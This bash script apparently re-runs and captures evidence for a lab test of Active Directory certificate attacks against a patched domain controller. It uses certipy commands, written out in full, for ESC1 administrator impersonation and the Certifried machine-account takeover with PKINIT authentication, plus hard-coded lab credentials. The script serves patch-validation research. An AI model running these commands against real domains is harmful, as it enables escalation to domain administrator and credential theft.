#!/usr/bin/env bash
# Row 80: re-capture the patched-latest outputs that were measured after the
# DC01 power cycle but never pulled: SCBE=2 esc1sid TGT (positive), SCBE=2 esc1
# SAN-only rejection (negative), and the Certifried row (dNSHostName refused,
# machine cert issued, PKINIT TGT). Copies the raw files to both
# evidence/05-retests/r3/80/ and evidence/02-config/2C/patched-latest/.
set -uo pipefail
BR="${BR:-patched-latest}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/80"; mkdir -p "$OUT"; cd "$LAB"
r3_push_ps
: > "$OUT/run.log"
DST="$BASE/evidence/02-config/2C/patched-latest"

log "DC state: SCBE=2, CMM=0x18"
set_dc 2 0x18 80-scbe2 | tee -a "$OUT/run.log"
grep -aE 'after_scbe|after_cmm' "$OUT/state-dc-80-scbe2.txt" | tee -a "$OUT/run.log"

log "issue esc1 (SAN only, negative) and esc1sid (SAN + request SID, positive)"
for n in esc1 esc1sid; do
    if [ "$n" = "esc1" ]; then
        req_user esc1 -upn administrator@lab.local
    else
        req_user esc1sid -upn administrator@lab.local -sid "$ADMIN_SID"
    fi
    cert_inspect "$n"
    kali "cat $n-carrier.txt" | tee -a "$OUT/run.log"
done

log "SCBE=2 auths"
auth_pfx esc1.pfx esc1-admin -username administrator -domain lab.local
auth_pfx esc1sid.pfx esc1sid-admin -username administrator -domain lab.local
kdc_events "80-auth" 6

log "Certifried: create a machine account"
CF=""
for cand in CF03 CF04 CF05; do
    kali "timeout 120 certipy account create -u alice@lab.local -p 'P@ssw0rd-alice' -user '$cand\$' -pass 'FakePass123!' -dc-ip 10.0.0.10 -ns 10.0.0.10 > cf-create-$cand.txt 2>&1; echo RC=\$? >> cf-create-$cand.txt"
    if kali "grep -qE 'Successfully created|created the account' cf-create-$cand.txt" >/dev/null 2>&1; then CF="$cand"; break; fi
    log "  $cand create not clean, next"
done
log "  machine account: ${CF:-NONE}"
if [ -n "$CF" ]; then
    log "dNSHostName takeover attempt (expect 0000200B)"
    kali "timeout 120 certipy account update -u alice@lab.local -p 'P@ssw0rd-alice' -user '$CF\$' -dns dc01.lab.local -dc-ip 10.0.0.10 -ns 10.0.0.10 > cf-update.txt 2>&1; echo RC=\$? >> cf-update.txt"
    kali "grep -aE '0000200B|CONSTRAINT|Updating|Error|error' cf-update.txt | head -6" | tee -a "$OUT/run.log"

    log "Machine certificate for $CF (own dNSHostName)"
    for i in 1 2 3 4; do
        kali "timeout 180 certipy req -u '$CF\$' -p 'FakePass123!' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template Machine -out cf > cf-req.txt 2>&1; echo RC=\$? >> cf-req.txt"
        kali "grep -q 'Successfully requested certificate' cf-req.txt" >/dev/null 2>&1 && break
        sleep 60
    done
    kali "grep -aE 'Request ID|Successfully|Got certificate|error|Error' cf-req.txt | head -6" | tee -a "$OUT/run.log"
    cert_inspect cf
    kali "cat cf-carrier.txt" | tee -a "$OUT/run.log"

    log "PKINIT as $CF\$"
    auth_pfx cf.pfx cf-admin
    kali "grep -aE 'Got TGT|NT hash|KDC_ERR|Using principal|error' cf-admin.txt | head -8" | tee -a "$OUT/run.log"

    log "delete the test machine account"
    kali "timeout 120 certipy account delete -u alice@lab.local -p 'P@ssw0rd-alice' -user '$CF\$' -dc-ip 10.0.0.10 -ns 10.0.0.10 > cf-delete.txt 2>&1; echo RC=\$? >> cf-delete.txt"
    kali "grep -aE 'Deleting|Successfully|error|Error' cf-delete.txt | head -4" | tee -a "$OUT/run.log"
fi

log "pull Kali evidence"
pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"

{
    echo "item80 patched-latest re-capture, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
    echo "--- DC state (verified) ---"
    grep -aE 'after_scbe|after_cmm' "$OUT/state-dc-80-scbe2.txt" 2>/dev/null
    echo "--- carriers ---"
    for n in esc1 esc1sid cf; do echo "[$n]"; cat "$OUT/kali/$n-carrier.txt" 2>/dev/null; done
    echo "--- SCBE=2 auths ---"
    echo "[esc1 SAN-only, expect rejected]"; summary_auth "$OUT/kali/esc1-admin.txt"
    echo "[esc1sid extension, expect TGT]"; summary_auth "$OUT/kali/esc1sid-admin.txt"
    echo "--- Certifried ---"
    echo "[create]"; grep -aE 'Successfully|created|error|Error' "$OUT/kali"/cf-create-*.txt 2>/dev/null | head -4
    echo "[dNSHostName takeover, expect 0000200B]"; grep -aE '0000200B|CONSTRAINT|Updating|error|Error' "$OUT/kali/cf-update.txt" 2>/dev/null | head -6
    echo "[machine cert]"; grep -aE 'Request ID|Successfully|Got certificate|error|Error' "$OUT/kali/cf-req.txt" 2>/dev/null | head -6
    echo "[PKINIT, expect TGT + hash]"; summary_auth "$OUT/kali/cf-admin.txt"
    echo "--- KDC events ---"
    grep -a -cE '^--- id=' "$OUT/kdc-80-auth.txt" 2>/dev/null
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"

# Mirror the re-run outputs into the branch evidence folder (row 80).
for f in esc1-req.txt esc1-auth.txt esc1sid-req.txt esc1sid-auth.txt \
         cf-create.txt cf-update.txt cf-req.txt cf-auth.txt \
         state-dc-80-scbe2.txt kdc-80-auth.txt summary.txt; do
    src="$OUT/kali/$f"; [ -f "$src" ] || src="$OUT/$f"
    [ -f "$src" ] && cp "$src" "$DST/r3-rerun-$(basename "$f")"
done
for f in "$OUT"/kali/cf-create-*.txt "$OUT"/kali/cf-update.txt "$OUT"/kali/cf-req.txt "$OUT"/kali/cf-admin.txt; do
    [ -f "$f" ] && cp "$f" "$DST/r3-rerun-$(basename "$f")"
done
cp "$OUT/summary.txt" "$DST/r3-rerun-summary.txt" 2>/dev/null
echo "RESULT: ITEM80_RERUN_DONE"
